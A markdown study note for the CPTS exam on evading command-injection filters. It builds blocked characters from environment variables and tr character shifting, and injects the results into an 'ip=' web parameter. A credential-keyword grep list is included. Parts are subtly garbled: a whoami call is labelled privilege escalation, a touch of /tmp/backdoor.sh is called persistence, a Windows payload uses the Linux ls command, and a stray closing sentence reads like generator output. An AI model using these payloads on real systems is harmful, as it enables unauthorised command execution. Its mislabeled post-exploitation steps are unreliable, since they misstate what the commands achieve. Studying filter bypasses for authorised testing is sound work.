```markdown
---
tags:
  - cpts
  - penetration-testing
  - "Bypassing Other Blacklisted Characters"
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# Bypassing Other Blacklisted Characters

> **🎯 Objective:** Learn advanced techniques for generating blacklisted characters using environment variables and character manipulation.

---

## 📋 Overview

Beyond injection operators and space characters, many other characters are commonly blacklisted in command injection filters. The most frequently blocked characters include:

- Forward slash (`/`)
- Backslash (`\`)
- Semicolon (`;`)

This section demonstrates sophisticated techniques to generate any required character while avoiding direct use of blacklisted characters.

**Key Concepts:**
- Environment variable extraction
- Character shifting techniques

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
printenv | grep "/"
printenv | grep ";"
```

### Service-Specific Enumeration
```bash
echo ${PATH}
echo ${LS_COLORS}
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Forward slash blocked in command injection | Prevents directory traversal and file path manipulation | High |
| Semicolon blocked in command injection | Prevents chaining commands | Medium |

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Linux Environment Variable Extraction
```bash
# Extract forward slash from PATH variable
echo ${PATH:0:1}
```

**Web Application Usage:**
```http
ip=127.0.0.1%0als${PATH:0:1}home
```

### Attack Vector 2: Windows Character Extraction
```cmd
# Extract backslash from HOMEPATH variable
echo %HOMEPATH:~6,-11%
```

**Web Application Usage:**
```http
ip=127.0.0.1%0als%WINDIR:~2,1%home
```

### Attack Vector 3: Character Shifting Techniques
```bash
# Shift character to generate semicolon
echo $(tr '!-}' '"-~'<<<:)
```

**Web Application Usage:**
```http
ip=127.0.0.1$(tr '!-}' '"-~'<<<:) whoami
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Use extracted characters to escalate privileges
echo $(tr '!-}' '"-~'<<<:)${IFS}whoami
```

### Persistence & Lateral Movement
```bash
# Create a persistent backdoor using extracted characters
echo $(tr '!-}' '"-~'<<<:)${IFS}touch /tmp/backdoor.sh
```

---

## 🗺️ Exam Mental Model

```text
Bypassing Blacklisted Characters -> Environment Variable Extraction -> Character Shifting Techniques
```

> [!SUCCESS] Bypass Rule of Thumb
> Always look for environment variables containing the required characters.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Command injection with blacklisted character bypass | Monitor for unusual use of environment variables and character shifting techniques | Implement strict input validation and filtering |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Use environment variable extraction to generate blacklisted characters.
> 2. Character shifting can be used when direct generation is blocked.
> 3. Monitor for unusual use of environment variables.

---

## 🔗 Related Topics

- [[Command Injection]]
- [[Environment Variables]]
- [[Character Encoding]]

---

## 🧪 Practice

- [ ] HTB Room: Bypassing Blacklisted Characters
- [ ] CTF Challenge: Character Shifting Techniques
```

This structured format ensures that the content is organized and exam-focused, making it easier for students to prepare for the CPTS certification.